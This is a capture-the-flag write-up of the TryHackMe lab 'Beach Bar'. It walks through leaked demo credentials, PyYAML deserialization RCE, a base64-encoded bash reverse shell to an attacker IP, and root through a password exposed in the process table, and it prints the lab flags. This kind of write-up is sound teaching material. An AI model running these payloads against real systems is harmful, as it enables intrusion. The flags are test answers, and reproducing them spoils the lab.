# **Beach Bar**

Room: https://tryhackme.com/room/hh-beachbar-d849f7f7

Author: `xG//05t`
Date: August 1, 2026

> **Note:** This document is written for educational purposes and covers a deliberately vulnerable lab machine deployed by TryHackMe. All credentials, hashes, and flags are left unmasked because the host is destroyed at the end of the session.

> **Note:** This room continues the Byte Lotus arc from Hacker Holidays 2026. The briefing frames three hints that map cleanly onto the kill chain: a jukebox queue that "takes requests, any kind" (deserialization RCE), "a DJ who never logs out" (static demo credentials), and "a service down the boardwalk quietly announcing something" (a root process leaking a secret on its command line).

---

# **Summary**

Beach Bar is a single Ubuntu 24.04 host running a Flask jukebox management app behind Gunicorn on port 80. The app ships with a demo DJ account whose credentials are left in an HTML comment on the login page. Once authenticated, the playlist `/import` feature round-trips user-supplied YAML through an unsafe PyYAML loader, giving arbitrary Python object construction and therefore command execution as the web service account `bartender`.

Privilege escalation does not involve a hidden network service. The `jukeboxd` streaming daemon runs as root and takes its stream password as a command-line argument, which puts the secret in `/proc/<pid>/cmdline` where any local user can read it with `ps`. That password is reused for the root account.

Two flags: user and root.

---

# **Attack Chain**

```
nmap/rustscan
  -> 22/tcp OpenSSH 9.6p1, 80/tcp Gunicorn (Flask)
  -> GET /login
      -> demo credentials dj:dj in an HTML comment (ticket BAR-7)
  -> POST /login
      -> Flask session cookie {"user":"dj"}
  -> GET /export
      -> playlist YAML schema disclosed
  -> POST /import
      -> unsafe PyYAML load
      -> !!python/object/apply:os.system
      -> reverse shell over 443 as bartender (uid 1001)
  -> USER FLAG: /home/bartender/user.txt
  -> ps aux
      -> root process jukeboxd.py --stream-pass SunsetSpritz2024!
      -> credential reuse
  -> su - root
  -> ROOT FLAG: /root/root.txt
```

---

# **1. Reconnaissance**

`rustscan` sweeps the full 1 to 65535 range by default and pipes straight into `nmap` for service detection, so a single command establishes the complete external TCP surface.

```bash
rustscan -a 10.65.191.116 --ulimit 5000 -- -n -Pn -sV -sC -oN BeachBar.nmap
```

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack ttl 62 Gunicorn
|_http-server-header: gunicorn
| http-methods:
|_  Supported Methods: OPTIONS HEAD GET
| http-title: Beach Bar // Sign in
|_Requested resource was /login
```

Two ports total. `OpenSSH 9.6p1 Ubuntu 3ubuntu13.18` pins the host to Ubuntu 24.04 Noble and is current, so it is not the way in. Port 80 is `Gunicorn`, which means a Python WSGI application, and the redirect to `/login` with the title `Beach Bar // Sign in` confirms a Flask app with an authentication gate.

The important negative result is that nothing else is exposed. The briefing promised a service "down the boardwalk," so that service is either bound to loopback or is not a network service at all. Park that until after the foothold.

---

# **2. Credential Disclosure on the Login Page**

Pull the login page and read the source rather than the rendered form.

```bash
curl -sD- http://10.65.191.116/login -o login.html
cat login.html
```

The response sets no cookie on `GET` but does send `Vary: Cookie`, so the session is minted only after authentication. Further down the body:

```html
<div class="card" style="max-width:420px;margin:48px auto;">
  <h1>DJ booth sign-in</h1>
  <p class="muted">Manage the jukebox playlists for tonight's set.</p>
  <!--
    staff note: the demo DJ login is still enabled for the soft opening.
    dj / dj  -- swap this before the season starts (ticket BAR-7)
  -->
  <form method="post">
```

Credentials `dj` / `dj` sitting in a comment, along with the ticket number that was never closed. This is the "DJ who never logs out."

Authenticate and keep the jar:

```bash
curl -s -c jar.txt -d 'username=dj&password=dj' \
  http://10.65.191.116/login -o /dev/null
cat jar.txt
```

```
#HttpOnly_10.65.191.116 FALSE   /       FALSE   0       session eyJ1c2VyIjoiZGoifQ.am53aQ.RJx597Z8IdlgdpWOLwkhPOI1lYM
```

The cookie body base64-decodes to `{"user":"dj"}`. No role field, no privilege claim. Authorization in this app keys off the username string alone, which means forging a cookie would only matter if a more privileged account name existed. It does not, so the demo login is the full extent of what is needed.

---

# **3. Mapping the Application**

```bash
curl -s -b jar.txt http://10.65.191.116/dashboard -o dash.html
grep -oE '(action|href|src)="[^"]+"' dash.html | sort -u
```

The authenticated nav exposes four routes:

```
/dashboard
/import
/export
/logout
```

And the dashboard body states the design flaw outright:

```html
<div class="card">
  <h2>Playlists</h2>
  <p class="muted">
    Bring a set from another night: <a class="dl" href="/export">Export</a>
    the current playlist as YAML, tweak it, and load it back via
    <a class="dl" href="/import">Import</a>.
  </p>
</div>
```

An application that accepts user-supplied YAML and loads it server side is a deserialization target. PyYAML's default `yaml.load()` without `SafeLoader`, and its `unsafe_load()`, both construct arbitrary Python objects from tags like `!!python/object/apply`. That is not parsing, it is code execution.

Pull the legitimate schema first so the payload does not die on a structure check before reaching the loader:

```bash
curl -s -b jar.txt http://10.65.191.116/export -o playlist.yml
cat playlist.yml
```

```yaml
# Beach Bar jukebox playlist export
playlist:
  name: Sunset Session
  vibe: golden hour
  tracks:
    - artist: Khruangbin
      title: Maria Tambien
    - artist: Men I Trust
      title: Show Me How
    - artist: Crumb
      title: Locket
```

Nested schema: a top-level `playlist` key with `name`, `vibe`, and a `tracks` list. Check the import form for field names and encoding:

```bash
curl -s -b jar.txt http://10.65.191.116/import -o import.html
grep -oE '(action|method|enctype)="[^"]+"|name="[^"]+"|type="[^"]+"' import.html
```

```html
<form method="post" enctype="multipart/form-data">
  <textarea id="playlist" name="playlist" ...></textarea>
  <input type="file" id="playlist_file" name="playlist_file" accept=".yml,.yaml">
```

Two inputs, `playlist` for pasted text and `playlist_file` for upload, both `multipart/form-data`.

---

# **4. Confirming the Deserialization with an Out of Band Probe**

`os.system` swallows stdout, so a callback is the cleanest non-blind proof. ICMP avoids any shell quoting complexity.

Listener on the attack box:

```bash
sudo tcpdump -i tun0 -n icmp
```

Payload built inside the legitimate schema so a `KeyError` traceback cannot muddy the result:

```bash
cat > probe.yml <<'EOF'
playlist:
  name: Sunset Session
  vibe: golden hour
  tracks:
    - artist: !!python/object/apply:os.system ["ping -c 3 192.168.135.141"]
      title: Locket
EOF

curl -s -b jar.txt -F 'playlist=<probe.yml' http://10.65.191.116/import | \
  grep -A4 -E 'flash|<h1>|<pre>'
```

Note the `<` in `-F 'playlist=<probe.yml'`, which sends the file contents as the field value rather than as a file attachment.

Three echo request and reply pairs land on `tun0`:

```
18:49:02.743683 IP 10.65.191.116 > 192.168.135.141: ICMP echo request, id 1200, seq 1, length 64
18:49:03.745762 IP 10.65.191.116 > 192.168.135.141: ICMP echo request, id 1200, seq 2, length 64
18:49:04.748614 IP 10.65.191.116 > 192.168.135.141: ICMP echo request, id 1200, seq 3, length 64
```

The HTTP response is more generous than it needed to be:

```html
<pre>{'playlist': {'name': 'Sunset Session', 'vibe': 'golden hour',
'tracks': [{'artist': 0, 'title': 'Locket'}]}}</pre>
<p class="muted">Queued for tonight's set.</p>
```

The `artist` field renders as `0`. That is the return code of `os.system()` serialized straight into the page, which gives a semi-blind exit-status oracle for any later command where a full shell round trip is not wanted.

---

# **5. Reverse Shell as bartender**

Base64 encode the payload so YAML quoting and shell metacharacters cannot collide. Port 443 rather than 4444, since 443 blends into normal egress and 4444 is the first thing any egress filter flags.

```bash
echo -n 'bash -i >& /dev/tcp/192.168.135.141/443 0>&1' | base64 -w0
```

```
YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEzNS4xNDEvNDQzIDA+JjE=
```

```bash
cat > shell.yml <<'EOF'
playlist:
  name: Sunset Session
  vibe: golden hour
  tracks:
    - artist: !!python/object/apply:os.system ["echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjEzNS4xNDEvNDQzIDA+JjE= | base64 -d | bash"]
      title: Locket
EOF
```

Listener. `penelope` handles the PTY upgrade automatically and logs the session to disk, which removes the usual `python3 -c 'import pty;pty.spawn'` then `stty raw -echo; fg` dance. Binding 443 requires `sudo`.

```bash
sudo penelope -i tun0 -p 443
```

Fire the payload. The `curl` blocks until the shell dies, which is expected since `os.system` waits on the child.

```bash
curl -s -b jar.txt -F 'playlist=<shell.yml' http://10.65.191.116/import
```

```
[+] Listening for reverse shells on 192.168.135.141:443
[+] [New Reverse Shell] => tryhackme-2404 10.65.191.116 Linux-x86_64 bartender(1001) Session ID <1>
[+] Upgrading shell to PTY...
[+] PTY upgrade successful via /usr/bin/python3
[+] Interacting with session [1] - PTY - Menu key F12
bartender@tryhackme-2404:/opt/beach-bar/webapp$
```

```bash
id; hostname
```

```
uid=1001(bartender) gid=1001(bartender) groups=1001(bartender)
tryhackme-2404
```

---

# **6. User Flag**

```bash
cat /home/bartender/user.txt
```

```
THM{y4ml_pl4yl1st_pwns_th3_b34ch}
```

The home directory holds nothing else useful. No `.ssh`, no shell history, no stashed configuration:

```bash
ls -lah /home/bartender/
```

```
-rw-r--r-- 1 bartender bartender  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 bartender bartender 3.7K Feb 25  2020 .bashrc
-rw-r--r-- 1 bartender bartender  807 Feb 25  2020 .profile
-rw-r----- 1 bartender bartender   34 Jun 11 12:59 user.txt
```

---

# **7. Post Exploitation Enumeration**

The instinct here was that the "boardwalk service quietly announcing something" would be a loopback-bound listener invisible to the external scan. That instinct was wrong and cost time.

```bash
ss -tlnp
```

```
LISTEN 0 2048        0.0.0.0:80    0.0.0.0:*
LISTEN 0 4096        0.0.0.0:22    0.0.0.0:*
LISTEN 0 4096     127.0.0.54:53    0.0.0.0:*
LISTEN 0 4096  127.0.0.53%lo:53    0.0.0.0:*
LISTEN 0 4096           [::]:22       [::]:*
```

Nothing beyond the two exposed ports and `systemd-resolved`. `ss -ulnp` is equally empty. There is no hidden service.

The application directory is small and worth reading in full:

```bash
ls -la /opt/beach-bar/
```

```
drwxr-xr-x 5 systemd-coredump ubuntu    4096 Jun 11 13:21 .
drwxr-xr-x 2 systemd-coredump ubuntu    4096 Jun 11 13:00 jukeboxd
drwxr-xr-x 5 root             root      4096 Jun 11 10:55 venv
drwxr-xr-x 4 bartender        bartender 4096 Jun 11 13:02 webapp
```

Three components. The `webapp` is the Flask app already exploited. The `venv` confirms `PyYAML-6.0.2`, `flask-3.0.3`, `gunicorn-22.0.0`. The `jukeboxd` directory holds a single 623 byte `jukeboxd.py` that is not part of the web app.

The `systemd-coredump:ubuntu` ownership is a UID mapping artifact from however the room was packaged, not a finding.

`peass_ng` was run through Penelope's module menu to sweep the rest of the host. Manual enumeration was preferred for the targeted checks since every Penelope privesc module writes files to the target, and this box is small enough that four files and a process listing cover it.

---

# **8. Credential Disclosure in the Process Table**

The process listing is where the room actually resolves.

```bash
ps aux | grep -v ']'
```

```
root  611  0.0  0.2  20176 11740 ?  Ss  22:44  0:00 /opt/beach-bar/venv/bin/python /opt/beach-bar/jukeboxd/jukeboxd.py --stream-pass SunsetSpritz2024! --bitrate 320k
root  612  0.0  0.6  34276 24432 ?  Ss  22:44  0:00 /opt/beach-bar/venv/bin/python3 /opt/beach-bar/venv/bin/gunicorn -w 2 -b 0.0.0.0:80 --user bartender --group bartender app:app
```

`jukeboxd.service` runs as root and takes its stream password as a command-line argument. On Linux, `/proc/<pid>/cmdline` is world-readable with no permission gate, so every local account on the box can read that secret with a bare `ps`. The daemon started at boot and has been publishing the credential in the process table ever since.

That is the "service down the boardwalk quietly announcing something." Not a port. The process table.

```
--stream-pass SunsetSpritz2024!
```

---

# **9. Root via Credential Reuse**

```bash
su - root
```

```
Password: SunsetSpritz2024!
root@tryhackme-2404:~# id
uid=0(root) gid=0(root) groups=0(root)
```

The stream password is reused verbatim for the root account.

---

# **10. Root Flag**

```bash
cat /root/root.txt
```

```
THM{cr3d3nt14l_r3us3_4t_th3_b34ch_b4r}
```

Cleanup of the files linpeas left in `/tmp`:

```bash
rm -f /tmp/linpeas_host_checker_*
```

---

# **Secondary Findings**

None of these were needed for either flag, but all three are real and all three are alternate root paths or genuine exposure.

**Writable files in root execution paths.** As `bartender`:

```
/etc/profile
/etc/profile.d/gawk.sh
/etc/ld.so.conf.d/x86_64-linux-gnu.conf
/etc/init.d/unattended-upgrades
/etc/systemd/networkd.conf
```

`/etc/profile.d/gawk.sh` executes on any root interactive login, and a writable `ld.so.conf.d` entry allows library path injection. Either gives root without touching the credential.

**IMDS instance role credentials.** The host is an EC2 spot instance `i-0589c24fe0574c056` in `us-east-1` under account `739930428441`, with instance profile `vulnerable-machine`. The metadata endpoint serves live STS credentials:

```
AccessKeyId     : <REDACTED_AWS_ACCESS_KEY_ID>
SecretAccessKey : <REDACTED_AWS_SECRET_ACCESS_KEY>
Expiration      : 2026-08-02T05:18:25Z
```

This belongs to the TryHackMe deployment layer rather than the room design, and the role scope was not probed.

**Kernel exposure.** Kernel `7.0.0-1009-aws` flagged as likely vulnerable to CVE-2026-43284 (xfrm-ESP) and CVE-2026-43500 (rxrpc), with unprivileged user namespaces enabled and no modprobe mitigation in place. Not exercised.

---

# **Notes**

The lesson worth carrying out of this room is not the YAML bug. Unsafe deserialization is well documented and a `SafeLoader` one-liner fixes it.

The privesc is the part that shows up repeatedly in real environments. Passing a secret as a command-line argument feels private because the operator typed it once into a unit file, but argv is public by design on Linux. Anyone with a shell reads it. The correct pattern is `EnvironmentFile=` in the systemd unit pointing at a mode 600 file, or having the daemon read the credential from a protected path at startup. Credential reuse between the service and the root account then turns a disclosure into a full compromise.

Operationally, the mistake made here was reaching for `ss -tlnp` first and staying with the listener theory for too long after it came back empty. When a target is known to be running something interesting that the external scan cannot see, the process table deserves a look at the same moment as the listener table. Not on a port does not mean not running.
